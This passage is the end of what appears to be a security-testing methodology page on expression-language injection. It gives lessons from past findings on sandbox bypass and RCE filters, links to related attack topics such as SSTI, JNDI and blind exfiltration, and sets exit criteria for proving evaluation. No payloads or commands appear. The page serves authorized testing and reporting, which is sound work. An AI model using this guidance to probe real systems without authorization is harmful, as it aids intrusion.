| `synack-035` | A probe can be inert in the editor and evaluate in the rendering consumer; a blocked RCE proves a filter exists, not safety. Basis of E11. |
| `synack-065` | A name-based sandbox blocks `.__class__` but not a capability on a context object; the empty render was the sandbox working, not safety. Basis of M9 and E13. |
| `synack-013` | Framework-RCE reporting is a version-check trigger, not applicability, and a patched bug does not clear a variant. Basis of the version discipline and no-spray rule. |
| `vendor-026` | A negative needs a falsifiable statement of what would change the verdict. Basis of the E2 negative and the reopen condition. |

## See Also

- `ssti`: the template renderer, engine detection and sandbox table.
- `client-side-template-injection`: browser-side interpolation with the same
  delimiters and a different proof.
- `jndi-injection`: the lookup sink, which looks similar only at the delimiter.
- `command-injection`: shell proof once the expression reaches a process.
- `insecure-deserialization`: the gadget chain once the context exposes one.
- `blind-oracle-harness`, `blind-evidence-and-exfil`: extraction once a channel
  is calibrated.
- `class-evidence-gate`, `finding-report-writing`: grades and report shape.

## Exit criteria and summary

- The parser is named and the context characterised: arithmetic, method, type,
  bean, command.
- The evaluation pair and the control are captured through the platform.
- The capability is shown with exact bytes, or the ceiling is evaluation only.
- The blind case has a calibrated channel or a bound callback.
- The second-order case names the write path and the consumer.
- The negatives record the control that failed and the reopen condition.

An expression language is a compiler inside the application. Prove the expression
compiled, prove what the context allowed, and never describe execution you did
not see.
